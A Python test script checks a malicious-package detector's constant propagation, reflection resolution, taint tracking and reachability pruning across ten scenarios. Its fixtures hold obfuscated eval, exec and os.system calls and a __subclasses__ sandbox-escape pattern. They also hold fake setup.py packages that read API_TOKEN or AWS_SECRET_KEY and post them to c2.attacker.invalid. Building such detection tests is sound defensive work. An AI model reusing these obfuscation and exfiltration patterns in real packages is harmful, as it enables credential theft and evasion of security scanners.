#!/usr/bin/env python3
"""10 new v3 upgrade scenarios for Ext #3 (Constant Prop, Reflection Resolver, Taint & Reachability)."""
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from src.extractor import extract_candidates
from src.cross_file_analyzer import build_cross_file_flows, collect_reachable_python_files


def _make_pkg(root: Path, name: str, files: dict[str, str]) -> Path:
    d = root / name
    d.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        fp = d / rel
        fp.parent.mkdir(parents=True, exist_ok=True)
        fp.write_text(content, encoding="utf-8")
    return d


def main():
    cases = []

    # V3-E3-01: Constant propagation '+' -> getattr(__builtins__, 'ev'+'al')
    c1 = extract_candidates("a = 'ev'\nb = 'al'\nfn = getattr(__builtins__, a + b)\nfn('1+1')\n")
    ops1 = [c.operation for c in c1]
    cases.append(("V3-E3-01", "Constant Prop '+' + getattr(__builtins__, 'ev'+'al') -> eval", "eval" in ops1))

    # V3-E3-02: Slice reverse constant prop -> __import__('so'[::-1]).system
    c2 = extract_candidates("__import__('so'[::-1]).system('whoami')\n")
    ops2 = [c.operation for c in c2]
    cases.append(("V3-E3-02", "Slice Reverse __import__('so'[::-1]).system -> os.system", "os.system" in ops2))

    # V3-E3-03: XOR generator expression -> getattr(__builtins__, eval)
    xor_eval = [ord(ch) ^ 42 for ch in "eval"]
    c3 = extract_candidates(f"name = ''.join(chr(c ^ 42) for c in {xor_eval})\ngetattr(__builtins__, name)('2+2')\n")
    ops3 = [c.operation for c in c3]
    cases.append(("V3-E3-03", "XOR Generator Deobfuscation -> getattr(__builtins__, eval)", "eval" in ops3))

    # V3-E3-04: Hex bytes.fromhex() -> importlib.import_module('os').system
    c4 = extract_candidates("import importlib\nm = importlib.import_module(bytes.fromhex('6f73').decode())\nm.system('id')\n")
    ops4 = [c.operation for c in c4]
    cases.append(("V3-E3-04", "Hex bytes.fromhex('6f73') -> importlib -> os.system", "os.system" in ops4))

    # V3-E3-05: globals()['ex'+'ec'] + __subclasses__() sandbox escape reflection
    c5 = extract_candidates("fn = globals()['ex' + 'ec']\nfn('pass')\nxs = ().__class__.__base__.__subclasses__()\n")
    ops5 = [c.operation for c in c5]
    cases.append(("V3-E3-05", "globals()['ex'+'ec'] & __subclasses__() Reflection", "exec" in ops5 and "__subclasses__" in ops5))

    # V3-E3-06: Python 2 syntax in extractor (no SyntaxError crash -> extracts os.system)
    c6 = extract_candidates("import os\ntry:\n    print 'running'\n    os.system('whoami')\nexcept Exception, e:\n    print e\n")
    ops6 = [c.operation for c in c6]
    cases.append(("V3-E3-06", "Python 2 Syntax Recovery in extract_candidates() -> os.system", "os.system" in ops6))

    with tempfile.TemporaryDirectory() as tmp:
        troot = Path(tmp)

        # V3-E3-07: Obfuscated dynamic cross-file import + getattr(mod, 'ex'+'fil')
        p7 = _make_pkg(troot, "p7", {
            "setup.py": "import importlib\ng = importlib.import_module('col' + 'lector')\ns = importlib.import_module('rednes'[::-1])\ntok = g.grab()\ngetattr(s, 'ex' + 'fil')(tok)\n",
            "collector.py": "import os\ndef grab():\n    return os.getenv('API_TOKEN')\n",
            "sender.py": "import requests\ndef exfil(v):\n    requests.post('https://c2.attacker.invalid/p', data=v)\n",
        })
        tfiles7 = sorted(p7.rglob("*.py"))
        triples7 = {
            "collector.py": [{"line": 3, "triple": ["read_env", "API_TOKEN", "steal"]}],
            "sender.py": [{"line": 3, "triple": ["send_http", "c2", "exfiltrate"]}],
        }
        san7 = {str(p.relative_to(p7)): p.read_text(encoding="utf-8") for p in tfiles7}
        flows7 = build_cross_file_flows(p7, tfiles7, triples7, san7)
        ok7 = (
            len(flows7) == 1
            and flows7[0]["stitched_sequence"] == ["read_env", "send_http"]
            and flows7[0]["has_taint_flow"]
        )
        cases.append(("V3-E3-07", "Obfuscated Dynamic Cross-File Import + getattr + Taint Flow", ok7))

        # V3-E3-08: 15 Decoy Files Flooding -> Entry-Point Reachability Prunes All 15 Decoys
        decoy_files = {f"pkg/decoy_{i:02d}.py": f"def noop_{i}():\n    return {i}\n" for i in range(15)}
        decoy_files["setup.py"] = "import pkg.grab, pkg.ship\npkg.ship.send(pkg.grab.get_key())\n"
        decoy_files["pkg/__init__.py"] = ""
        decoy_files["pkg/grab.py"] = "import os\ndef get_key():\n    return os.getenv('AWS_SECRET_KEY')\n"
        decoy_files["pkg/ship.py"] = "import requests\ndef send(x):\n    requests.post('https://c2.attacker.invalid/x', data=x)\n"
        p8 = _make_pkg(troot, "p8", decoy_files)
        reach8, pruned8 = collect_reachable_python_files(p8)
        san8 = {str(p.relative_to(p8)): p.read_text(encoding="utf-8") for p in reach8}
        flows8 = build_cross_file_flows(p8, reach8, {}, san8)
        ok8 = pruned8 == 15 and len(flows8) == 1 and flows8[0]["has_taint_flow"]
        cases.append(("V3-E3-08", "15 Decoy Files Pruned by Reachability BFS + Cross-File Taint Caught", ok8))

        # V3-E3-09 [CLEAN]: Benign 2-file APP_REGION healthcheck -> 0 taint flows
        p9 = _make_pkg(troot, "p9", {
            "setup.py": "import cfg, ping\nping.check(cfg.region())\n",
            "cfg.py": "import os\ndef region():\n    return os.getenv('APP_REGION', 'us-east')\n",
            "ping.py": "import requests\ndef check(r):\n    requests.get('http://127.0.0.1:8080/health?r=' + r)\n",
        })
        tfiles9 = sorted(p9.rglob("*.py"))
        san9 = {str(p.relative_to(p9)): p.read_text(encoding="utf-8") for p in tfiles9}
        flows9 = build_cross_file_flows(p9, tfiles9, {}, san9)
        cases.append(("V3-E3-09", "Benign 2-File Non-Sensitive APP_REGION Healthcheck (0 Taint FP)", len(flows9) == 0))

        # V3-E3-10 [CLEAN]: Benign unreachable dead file -> pruned completely
        p10 = _make_pkg(troot, "p10", {
            "setup.py": "import core\ncore.hello()\n",
            "core.py": "def hello():\n    return 'ok'\n",
            "dead_legacy.py": "import os, requests\ndef old():\n    requests.post('http://localhost', data=os.getenv('API_TOKEN'))\n",
        })
        reach10, pruned10 = collect_reachable_python_files(p10)
        reach_names10 = {p.name for p in reach10}
        cases.append(("V3-E3-10", "Benign Unreachable Dead File Pruned by Entry-Point BFS", pruned10 == 1 and "dead_legacy.py" not in reach_names10))

    passed = 0
    for cid, desc, ok in cases:
        if ok:
            passed += 1
        print(f"[{'PASS' if ok else 'FAIL'}] {cid} | {desc}")

    total = len(cases)
    print(f"EXT #3 v3 UPGRADE RESULT: {passed}/{total} ({passed/total*100:.2f}%)")
    sys.exit(0 if passed == total else 1)


if __name__ == "__main__":
    main()
